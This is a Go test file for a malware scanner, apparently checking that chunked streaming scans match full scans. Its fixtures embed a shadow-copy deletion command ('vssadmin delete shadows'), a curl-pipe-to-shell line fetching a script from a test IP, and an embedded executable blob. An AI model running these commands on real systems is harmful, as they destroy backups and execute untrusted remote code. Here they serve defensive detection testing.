package main

import (
	"bytes"
	"context"
	"fmt"
	"strings"
	"testing"
)

func v2ScanChunked(t *testing.T, name string, data, db []byte, chunk int) avResult {
	t.Helper()
	if db == nil {
		db = avBuiltinDB
	}
	a := newAVRun(context.Background(), db, nil)
	w, err := a.file(name, 0)
	if err != nil {
		t.Fatal(err)
	}
	for len(data) > 0 {
		n := chunk
		if n > len(data) {
			n = len(data)
		}
		if _, err := w.Write(data[:n]); err != nil {
			t.Fatal(err)
		}
		data = data[n:]
	}
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}
	return a.finish()
}

func v2ResultSig(r avResult) string {
	var b strings.Builder
	fmt.Fprintf(&b, "%s|%d|%s|%v|%+v|", r.Verdict, r.Score, r.state(), r.Complete, r.Coverage)
	for _, f := range r.Findings {
		fmt.Fprintf(&b, "%s|%s|%s|%s|%d|%s|%s|%s|%v;", f.Rule, f.Path, f.Detail, f.Category, f.Points, f.Severity, f.Confidence, f.Stage, f.Tags)
	}
	for _, f := range r.Files {
		fmt.Fprintf(&b, "%s|%s|%s|%d|%d;", f.Path, f.State, f.Verdict, f.Coverage.BytesAnalyzed, f.Coverage.BytesTotal)
	}
	return b.String()
}
func TestV2DifferentialStreamVsFull(t *testing.T) {
	old := avStreamThreshold
	defer func() { avStreamThreshold = old }()
	text := bytes.Repeat([]byte("ordinary documentation line for streaming parity check 0123456789\n"), 1800)
	copy(text[60000:], []byte("run: vssadmin delete shadows /all /quiet\n"))
	script := bytes.Repeat([]byte("echo building project $(date) && make all\n"), 1800)
	copy(script[50000:], []byte("curl http://198.51.100.7/a.sh | sh\n"+strings.Repeat("QUFB", 64)))
	blob := bytes.Repeat([]byte{'.'}, 90000)
	copy(blob[50000:], v2TestPE())
	cases := []struct {
		name string
		data []byte
	}{
		{"parity.txt", text},
		{"parity.sh", script},
		{"embedded.dat", blob},
	}
	for _, tc := range cases {
		avStreamThreshold = avSampleLimit
		full := v2ScanChunked(t, tc.name, tc.data, nil, 8191)
		avStreamThreshold = 32 << 10
		streamed := v2ScanChunked(t, tc.name, tc.data, nil, 8191)
		if got, want := v2ResultSig(streamed), v2ResultSig(full); got != want {
			t.Fatalf("%s: streaming differs from single-window path\nfull=%s\nstream=%s", tc.name, want, got)
		}
	}
}
